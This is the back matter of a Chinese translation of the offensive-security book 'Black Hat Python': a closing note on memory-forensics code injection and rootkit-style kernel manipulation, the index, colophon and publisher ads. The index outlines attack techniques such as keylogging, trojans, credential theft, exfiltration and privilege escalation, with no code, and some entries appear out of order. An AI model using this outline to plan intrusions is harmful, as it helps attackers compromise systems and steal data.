现在你可以尝试对 *calc.exe* 之外的其他应用程序或服务进行逆向工程，以尝试此技术。你也可以扩展此技术，尝试操纵内核对象，这可以模拟rootkit行为。这些技术可以是熟悉内存取证的有趣方式，它们在你拥有对机器的物理访问权限或已攻破托管众多虚拟机的服务器时也很有用。

## 索引

注意：后跟 *f*、*n* 或 *t* 的页码分别表示图表、注释和表格。

### A

- 地址解析协议。*参见* ARP
- 缓存投毒
- AdjustTokenPrivileges函数，142
- AF_INET参数，10
- ARP（地址解析协议）
    - 缓存投毒，51–55
        - 添加支持函数，53–54
        - 编写投毒脚本，52–53
        - 检查缓存，51
        - 测试，54–55

### B

- BHPFuzzer类，81–82
- bing_menu函数，89–90
- Bing搜索引擎，87–93
    - 定义扩展器类，88–89
    - 解析结果的功能，90–91
    - 执行查询的功能，89–90
    - 测试，91–92，91f–93f
- bing_search函数，89–90
- Biondi, Philippe，47
- BitBlt函数，116
- 浏览器辅助对象，128–135
- 暴力破解攻击
    - 针对目录和文件位置，65–68
        - 应用扩展名列表进行测试，67–68
        - 创建扩展名列表，68
        - 从字典文件创建队列对象，66
        - 设置字典，68
        - 测试，68
    - 在HTML表单认证中，69–74
        - 管理员登录表单，69–70
        - 通用设置，70–71
        - HTML解析类，72–73
        - 粘贴字典，73
        - 主要暴力破解类，71–72
        - 请求流程，70
        - 测试，74
- build_wordlist函数，73
- Burp Extender API，75–99
    - 创建密码猜测字典，93–99
        - 将选定的HTTP流量转换为字典，95–96
        - 显示字典的功能，96–97
        - 测试，97–99，97f–99f
    - 创建Web应用模糊测试器，78–87
        - 访问Burp文档，78–81
        - 实现代码以满足要求，79–82
        - 加载扩展，83–84，83f–84f
        - 简单模糊测试器，82–83
        - 在攻击中使用扩展，84–87，85f–87f
    - 安装，76–77，77f
    - 与Bing API接口以显示所有虚拟主机，87–93
        - 定义扩展器类，88–89
        - 解析结果的功能，90–91
        - 执行查询的功能，89–90
        - 测试，91–92，91f–93f
- Jython独立JAR文件，76，77f
- BurpExtender类，79–80，88–90

### C

- Cain and Abel，74
- CANVAS，117，117n
- channel方法，32
- ClientConnected消息，28–29
- 代码注入
    - 攻击性取证自动化，156–161
    - Windows权限提升，147–149
- config目录，102
- connect_to_github函数，105–106
- Content-Length头，127
- count参数，48
- createMenuItem函数，88–89
- createNewInstance函数，79–80
- CreateProcess函数，139
- CredRequestHandler类，127
- ctypes模块，39–41

### D

- data目录，102
- Debug Probe选项卡，WingIDE，8
- 目标不可达消息，42，43f
- dir_bruter函数，67
- DirBuster项目，65
- display_wordlist函数，96–97

### E

- easy_install函数，3
- El Jefe项目，139
- encrypt_post函数，129–130
- encrypt_string函数，130
- 环境设置，1–8
    - Kali Linux，2–3
        - 默认用户名和密码，2
        - 桌面环境，2f
        - 确定版本，2
        - 下载镜像，2
        - 一般讨论，2
    - WingIDE，3–8
        - 访问，4f
        - 修复缺失的依赖项，4
        - 一般讨论，3–4
        - 检查和修改局部变量，8，8f
        - 安装，4
        - 打开空白Python文件，5f
        - 设置断点，5
        - 设置调试脚本，6，6f
        - 查看堆栈跟踪，6，7f
- Errors选项卡，Burp，84
- exfiltrate函数，132–133
- 数据窃取，128–135
    - 加密例程，129–130
    - 密钥生成脚本，133–134
    - 登录功能，131
    - 发布功能，132
    - 支持函数，129
    - 测试，134–135
- Extender选项卡，Burp，83，84f，99f
- extract_image函数，58–59

### F

- feed方法，71–72
- Fidao, Chris，59
- FileCookieJar类，71–72
- filter参数，48
- find_module函数，107
- 正向SSH隧道，30，30f
- Frisch, Dan，138

### G

- GDI（Windows图形设备接口），115–116
- GetAsyncKeyState函数，120
- get_file_contents函数，106
- GetForeGroundWindow函数，112–113
- getGeneratorName函数，79–80
- get_http_headers函数，58–59
- GetLastInputInfo函数，119
- get_mac函数，53–54
- getNextPayload函数，81–82
- GetOwner函数，140–141
- GET请求，62
- GetTickCount函数，119
- get_trojan_config函数，106
- GetWindowDC函数，116
- GetWindowTextA函数，112–113
- GetWindowThreadProcessId函数，112–113
- get_words函数，95–96
- github3模块，3
- GitHub感知型木马，101–109
    - 账户设置，102
    - 构建，105–108
    - 配置，104
    - 创建模块，103
    - 黑入导入功能，107–108
    - 改进和增强，109
    - 测试，108–109
- GitImporter类，107

### H

- handle_client函数，12–13
- handle_comment函数，94–95
- handle_data函数，73，94–95
- handle_endtag函数，73
- handle_starttag函数，72–73
- HashDump对象，155
- hashdump插件，153
- hasMorePayloads函数，80–82
- 十六进制转储函数，23–24
- hivelist插件，153
- HookManager类，114
- HTML表单认证，暴力破解，69–74
    - 管理员登录表单，69–70
    - 通用设置，70–71
    - HTML解析类，72–73
    - 粘贴字典，73
    - 主要暴力破解类，71–72
    - 请求流程，70
    - 测试，74
- HTMLParser类，69，72–73，94–95
- HTTP历史选项卡，Burp，85，85f

### I

- IBurpExtender类，79–80，88–89
- ICMP消息解码例程，42–46
    - 目标不可达消息，42–43，43f
    - 长度计算，44
    - 消息元素，42
    - 发送UDP数据报并解释结果，44–45
    - 测试，45–46
- IContextMenuFactory类，88–89
- IContextMenuInvocation类，88–89
- Iexplore.exe进程，128
- iface参数，48

### J

- Janzen, Cliff，138
- JSON格式，104
- Jython独立JAR文件，76，77f

### K

Kali Linux
- 默认用户名和密码，2
- 桌面环境，2f
- 确定版本，2
- 下载镜像，2
- 一般性讨论，2
- 安装软件包，3

KeyDown 事件，114

键盘记录，112–115

KeyStroke 函数，114

Khrais, Hussam，27n

Kuczmarski, Karol，107n

### L

LASTINPUTINFO 结构，119

load_module 函数，107

login_form_index 函数，124–125

login_to_tumblr 函数，131

logout_form 函数，124–125

logout_url 函数，124–125

### M

mangle 函数，96–97

浏览器中间人（MitB）攻击，124–128
- 创建 HTTP 服务器，127–128
- 定义，124
- 主循环，125–127
- 支持结构，124–125
- 测试，128
- 等待浏览器功能，126–127

中间人（MITM）攻击，51–55
- 添加支持函数，53–54
- 编写投毒脚本，52–53
- 检查缓存，51
- 测试，54–55

Metasploit，117

Microsoft。*参见* Bing 搜索引擎；Internet Explorer COM 自动化

MitB 攻击。*参见* 浏览器中间人攻击

MITM 攻击。*参见* 中间人攻击

module_runner 函数，108

modules 目录，102

mutate_payload 函数，82

### N

Nathoo, Karim，127

netaddr 模块，44, 46

类 netcat 功能，13–20
- 添加客户端代码，15–16
- 调用函数，14–15
- 命令执行功能，17–19
- 命令 shell，17–19
- 创建主函数，14–15
- 创建主服务器循环，16–17
- 创建存根函数，16–17
- 文件上传功能，17–19
- 导入库，13
- 设置全局变量，13
- 测试，19–20

网络基础，9–33
- 创建 TCP 客户端，10–11
- 创建 TCP 代理，20–25
    - 十六进制转储函数，23–24
    - proxy_handler 函数，22–23
    - 创建原因，20
    - 测试，25
- 创建 TCP 服务器，12–13
- 创建 UDP 客户端，11
- 类 netcat 功能。*参见* 类 netcat 功能
- SSH 隧道，30–33
    - 正向，30, 30f
    - 反向，30–33, 31f, 33f
    - 测试，33
- 使用 Paramiko 的 SSH，26–30
    - 创建 SSH 服务器，28–29
    - 安装 Paramiko，26
    - 密钥认证，26
    - 通过 SSH 在 Windows 客户端上运行命令，27–29
    - 测试，29–30

网络嗅探器，35–46
- 发现网段上的活动主机，36
- ICMP 消息解码例程，42–46
    - 目标不可达消息，42–43, 43f
    - 长度计算，44
    - 消息元素，42
    - 发送 UDP 数据报并解释结果，44–45
    - 测试，45–46
- IP 头解码例程，38–42
    - 避免位操作，39–40
    - 人类可读协议，40–41
    - 测试，41–42
    - 典型的 IPv4 头结构，39f
- 混杂模式，37
- 设置原始套接字嗅探器，37
- Windows 与 Linux，36–38
- __new__ 方法，41

py2exe，105n
PyCrypto 包，128n
PyHook 库，112n
Python GitHub API 库，102n
Python WMI 页面，139n
PyWin32 安装程序，138
Scapy，48, 48n
socket 模块，9n
SVNDigger，65n
VMWare Player，1n
Volatility 框架，152
Win32_Process 类文档，141n
Windows GDI，116n
WingIDE，4
Wireshark，35
OpenCV，56, 59–60
os.walk 函数，64
owned 标志，124–125

### O

攻击性取证自动化，151–161
- 直接代码注入，156–161
- 安装 Volatility，152
- 配置文件，152
- 恢复密码哈希，153–155

### P

数据包捕获文件处理。*参见* PCAP 处理
packet.show() 函数，49
Paramiko，26–30
- 创建 SSH 服务器，28–29
- 安装，26
- 通过 SSH 在 Windows 客户端上运行命令，27–29
- SSH 密钥认证，26
- 测试，29–30
密码猜测字典，93–99
- 将选定的 HTTP 流量转换为字典，95–96
- 显示字典的功能，96–97
- 测试，97–99, 97f–99f
Payloads 选项卡，Burp，85, 86f
PCAP（数据包捕获文件）处理，55–60
- 添加人脸检测代码，59
- 添加支持函数，58–59
- ARP 缓存投毒结果，53
- 编写处理脚本，56–57
- 图像提取脚本，55–60
- 测试，59–60
Perez, Carlos，147n
pip 包管理器，3
POP3 凭据，窃取，48, 50

在线资源
- Bing API 密钥，88n
- Burp，76
- Cain and Abel，74n
- Carlos Perez，147n
- 为仓库创建基本结构，102
- DirBuster 项目，65n
- El Jefe 项目，139
- 人脸检测代码，59
- 生成 Metasploit 载荷，117n
- 黑客 Python 导入功能，107n
- Hussam Khrais，27n
- Immunity Debugger，156n
- 输入/输出控制（IOCTL），37n
- Joomla 管理员登录表单，69
- Jython，76
- Kali Linux，2
- MessageBox shellcode，157
- netaddr 模块，46
- OpenCV，56n
- Paramiko，26
- PortSwigger Web Security，76
- 特权提升示例服务，138
- populate_offsets 函数，154–155
- PortSwigger Web Security，76
- 端口不可达错误，42
- Positions 选项卡，Burp，85, 86f
- post_to_tumblr 函数，132
- 特权提升，137–149
    - 代码注入，147–149
    - 安装示例服务，138
    - 安装库，138
    - 进程监控，139–141
        - 测试，141
        - 使用 WMI，139–141
    - 令牌权限，141–143
        - 自动检索已启用的权限，142–143
        - 输出和记录，143
    - 赢得与代码执行的竞赛，144–147
        - 创建文件监控器，144–146
        - 测试，146–147
- prn 参数，48
- 进程监控，139–141
    - 测试，141
    - 使用 WMI，139–141
- process_watcher 函数，140–141
- --profile 标志，152
- proxy_handler 函数，22–23
- Proxy 选项卡，Burp，85, 85f
- PSList 类，158–159
- py2exe，105
- PyCrypto 包，128n, 130
- PyHook 库，112, 120
- Python GitHub API 库，102
- PyWin32 安装程序，138
- response_handler 函数，23–25
- restore_target 函数，53–54
- reverse_forward_tunnel 函数，31–32
- 反向 SSH 隧道，30–33, 31f, 33f
- run 函数，103

### Q

Queue 对象，63–64, 66–67

### R

random_sleep 函数，131
ReadDirectoryChangesW 函数，144–146
receive_from 函数，23–24
recvfrom() 函数，11
registerIntruderPayloadGeneratorFactory 函数，79–80
RegistryApi 类，154–155
Repeater 工具，Burp，78
Request 类，62
request_handler 函数，23–25
request_port_forward 函数，32
reset 函数，81

### S

沙箱检测，118–122
Scapy 库，47–60
- ARP 缓存投毒，51–55
    - 添加支持函数，53–54
    - 编写投毒脚本，52–53
    - 检查缓存，51
    - 测试，54–55
- 安装，48
- PCAP 处理
    - 添加人脸检测代码，59
    - 添加支持函数，58–59
    - ARP 缓存投毒结果，53
    - 编写处理脚本，56–57
    - 图像提取脚本，55–60
    - 测试，59–60
- 窃取电子邮件凭据，48–50
    - 应用常见邮件端口的过滤器，49–50
    - 创建简单嗅探器，48–49
    - 测试，50
Scope 选项卡，Burp，92, 93f
截图，115–116
SeBackupPrivilege 权限，142t
安全外壳。*参见* SSH
SeDebugPrivilege 权限，142t
SelectObject 函数，116
SeLoadDriver 权限，142, 142t
sendto() 函数，11
server_loop 函数，16–17
SetWindowsHookEx 函数，112
shellcode 执行，116–118
SimpleHTTPServer 模块，117–118
Site map 选项卡，Burp，97f–98f
SMTP 凭据，窃取，48, 50
sniff 函数，48
SOCK_DGRAM 参数，11
socket 模块，9–10
- 构建 TCP 代理，20–21
- 创建 TCP 客户端，10–11
- 创建 TCP 服务器，12–13
- 创建 UDP 客户端，11
- 类 netcat 功能，13
SOCK_STREAM 参数，10–11

### T

tag_results 字典，72–73
TagStripper 类，94–96
Target 选项卡，Burp，92, 93f, 97f–98f
TCP 客户端，创建，10–11
TCP 代理
- 创建，20–25
    - 十六进制转储函数，23–24
    - proxy_handler 函数，22–23
    - 创建原因，20
    - 测试，25
TCPServer 类，127
TCP 服务器，创建，12–13
test_remote 函数，64
令牌权限，141–143
- 自动检索已启用的权限，142–143
- 输出和记录，143
transport 方法，32
木马
- GitHub 感知型，101–109
    - 账户设置，102
    - 构建，105–108
    - 配置，104
    - 创建模块，103
    - 黑客导入功能，107–108
    - 改进和增强，109
    - 测试，108–109

### U

UDP 客户端，创建，11
udp_sender 函数，44–45
urllib2 库，62, 116
urlopen 函数，62

### V

VMWare Player，1
Volatility 框架，151–161
- 直接代码注入，157–161
- 安装，152
- 配置文件，152
- 恢复密码哈希，153–155

### W

wait_for_browser 函数，126–127
wb 标志，17
Web 应用程序攻击，61–74
- 暴力破解目录和文件位置，65–68
    - 应用要测试的扩展名列表，67–68
    - 创建扩展名列表，68
    - 从字典文件创建 Queue 对象，66
    - 设置字典，68
    - 测试，68
- 暴力破解 HTML 表单认证，69–74
    - 管理员登录表单，69–70
    - 通用设置，70–71
    - HTML 解析类，72–73
    - 粘贴字典，73
    - 主要暴力破解类，71–72
    - 请求流程，70
    - 测试，74
- GET 请求
    - 简单，62
    - 使用 Request 类，62

### Web应用程序攻击，*续*
- 映射开源Web应用程序安装，63–65
- Socket库，62

### Web应用程序模糊测试器，78–87
- 访问Burp文档，78–81
- 实现代码以满足需求，79–82
- 加载扩展，83–84，83f–84f
- 简单模糊测试器，82–83
- 在攻击中使用扩展，84–87，85f–87f

### Win32_Process类，140–141，141n

### win32security模块，142–143

### Windows图形设备接口（GDI），115–116

### Windows权限提升，137–149
- 代码注入，147–149
- 安装示例服务，138
- 安装库，138
- 进程监控，139–141
    - 测试，141
    - 使用WMI，139–141
- 令牌权限，141–143
    - 自动检索已启用的权限，142–143
    - 输出和记录，143
- 在代码执行中赢得竞争，144–147
    - 创建文件监控器，144–146
    - 测试，146–147

### Windows木马任务，111–122
- 键盘记录，112–115
- 沙箱检测，118–122
- 截屏，115–116
- Shellcode执行，116–118

### WingIDE
- 访问，4f
- 修复缺失的依赖项，4
- 概述，3–4
- 检查和修改局部变量，8，8f
- 安装，4
- 打开空白Python文件，5f
- 设置断点，5
- 设置调试脚本，6，6f
- 查看堆栈跟踪，6，7f

### wordlist_menu函数，95–96

### Wuergler, Mark，139

170 索引

*Black Hat Python* 使用 New Baskerville、Futura、Dogma 和 TheSansMono-Condensed 字体排版。本书由伊利诺伊州梅尔罗斯公园的 Lake Book Manufacturing 印刷装订。纸张为 70# Husky Opaque，经可持续林业倡议（SFI）认证。

# 更新

访问 http://www.nostarch.com/blackhatpython 获取更新、勘误和其他信息。

NO STARCH PRESS 出版的更多实用书籍

**GRAY HAT PYTHON**
面向黑客和逆向工程师的Python编程
作者：JUSTIN SEITZ
2009年4月，216页，$39.95
ISBN 978-1-59327-192-3

**HACKING, 第2版**
漏洞利用的艺术
作者：JON ERICKSON
2008年2月，488页，附CD，$49.95
ISBN 978-1-59327-144-2

**THE IDA PRO BOOK, 第2版**
全球最流行反汇编器非官方指南
作者：CHRIS EAGLE
2011年7月，672页，$69.95
ISBN 978-1-59327-289-0

**METASPLOIT**
渗透测试指南
作者：DAVID KENNEDY, JIM O'GORMAN, DEVON KEARNS, and MATI AHARONI
2011年7月，328页，$49.95
ISBN 978-1-59327-288-3

**ANDROID SECURITY INTERNALS**
Android安全架构深入指南
作者：NIKOLAY ELENKOV
2014年10月，432页，$49.95
ISBN 978-1-59327-581-5

**PRACTICAL MALWARE ANALYSIS**
恶意软件剖析实践指南
作者：MICHAEL SIKORSKI and ANDREW HONIG
2012年2月，800页，$59.95
ISBN 978-1-59327-290-6

电话：
800.420.7240 或
415.863.9900

邮箱：
SALES@NOSTARCH.COM
网站：
WWW.NOSTARCH.COM